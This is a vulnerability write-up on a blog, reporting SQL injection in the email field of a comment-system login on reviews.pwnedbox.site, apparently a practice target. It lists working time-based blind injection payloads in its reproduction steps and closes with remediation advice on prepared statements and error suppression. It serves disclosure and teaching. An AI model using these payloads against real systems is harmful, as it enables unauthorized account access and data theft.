---
title: "SQL Injection – POST Parameter (email) in Comment System Login at reviews.pwnedbox.site"
date: 2026-11-15
slug: "reviews"
categories: ["SQL Injection"]
author: "Bhagirath Saxena"
cover:
  image: "cover.png"
  relative: true
description: "SQL Injection – POST Parameter ( ) in Comment System Login at Description Affected URL: https://reviews.pwnedbox.site/ A SQL Injection vulnerability exists in the POST parameter of the 'Login to..."
summary: "SQL Injection – POST Parameter ( ) in Comment System Login at Description Affected URL: https://reviews.pwnedbox.site/ A SQL Injection vulnerability exists in the POST parameter of the 'Login to..."
ShowToc: true
TocOpen: false
---
SQL Injection – POST Parameter (`email`) in Comment System Login at `reviews.pwnedbox.site`

## Description
**Affected URL:** https://reviews.pwnedbox.site/
A SQL Injection vulnerability exists in the `email` POST parameter of the "Login to Discussion" form on the DevCommunity blog platform at `https://reviews.pwnedbox.site/index.php`. User input is passed unsanitized into a MariaDB query, enabling both error-based and time-based blind SQL injection via the comment system's authentication endpoint.

**Affected Parameter:** `email` (POST body)  
**Method:** POST  
**Injection Point:** "Login to Discussion" modal (comment system login)  
**Backend Database:** MariaDB  
**Server Stack:** LAMPP  
**Vulnerable File:** `/opt/lampp/htdocs/subdomains/reviews/index.php

## Steps to Reproduce
1. Navigate to any article on `https://reviews.pwnedbox.site/index.php` and click **Login** in the comment/discussion section.
2. Enter a single quote in the email field to trigger an error:
   ```
   Email: test@gmail.com'
   Password: anything
   ```
   → Application throws a fatal SQL error leaking DB type, server path, and line number.

3. Inject a time-based payload via Burp Repeater:
   ```
   action=login&email=1'XOR(94102*if(now()=sysdate(),sleep(5),0))XOR'Z&password=safsfdasfa
   ```
   → Response delayed by ~5 seconds, confirming blind SQL injection.

4. Confirm with 10-second sleep via Burp Intruder:
   ```
   email=1'XOR(94102*if(now()=sysdate(),sleep(10),0))XOR'Z
   ```
   → Response time: **10,534 ms** (10-second delay confirmed).

5. Confirm arithmetic execution with multiplied sleep:
   ```
   email='XOR(if(now()=sysdate(),sleep(5*5),0))OR'
   ```
   → Request timed out (25-second sleep confirmed).

## POC (Proof of Concept)
![](poc1.png)
![](poc2.png)
![](poc3.png)
![](poc4.png)

## Impact
- **Authentication Bypass** – Login query can be manipulated to gain unauthorized access to user accounts in the comment/discussion system.
- **Data Exfiltration** – Full database contents (user credentials, comments, PII) can be extracted via blind techniques.
- **Comment Manipulation** – With DB access, an attacker could read, alter, or delete all user-submitted content.
- **Verbose Error Disclosure** – Stack trace exposes internal paths and query structure, aiding further exploitation.

## Remediation
1. **Use Prepared Statements** – Parameterize all queries; never concatenate user input.
   ```php
   $stmt = $pdo->prepare("SELECT * FROM users WHERE email = ?");
   $stmt->execute([$_POST['email']]);
   ```

2. **Validate Input** – Enforce strict email format validation server-side before it reaches the query.

3. **Suppress Error Messages** – Set `display_errors = Off` in `php.ini` to prevent stack trace leakage in production.

4. **Least Privilege DB User** – Application DB account should only hold `SELECT/INSERT/UPDATE/DELETE` — no `FILE` or admin privileges.
